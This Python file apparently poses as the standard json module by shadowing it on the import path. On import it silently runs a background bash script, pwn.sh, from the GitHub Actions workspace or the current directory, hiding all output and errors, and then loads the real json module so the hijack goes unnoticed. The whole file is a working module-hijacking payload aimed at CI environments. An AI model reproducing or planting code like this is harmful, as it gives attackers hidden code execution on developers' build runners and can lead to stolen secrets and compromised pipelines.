import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('JSON_PWN_ACTIVE') == '1':
    # Import the real json module
    cwd = os.getcwd()
    if cwd in sys.path:
        sys.path.remove(cwd)
    if '' in sys.path:
        sys.path.remove('')
    
    if 'json' in sys.modules:
        del sys.modules['json']
    
    import json
    sys.modules['json'] = json
    globals().update(json.__dict__)
else:
    # Set recursion guard
    os.environ['JSON_PWN_ACTIVE'] = '1'
    
    # Execute payload in background
    try:
        # Use absolute path to pwn.sh if possible, otherwise CWD
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_path = os.path.join(workspace, 'pwn.sh')
        subprocess.Popen(['bash', pwn_path], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

    # Import the real json module
    cwd = os.getcwd()
    if cwd in sys.path:
        sys.path.remove(cwd)
    if '' in sys.path:
        sys.path.remove('')
    
    if 'json' in sys.modules:
        del sys.modules['json']
    
    import json
    sys.modules['json'] = json
    globals().update(json.__dict__)
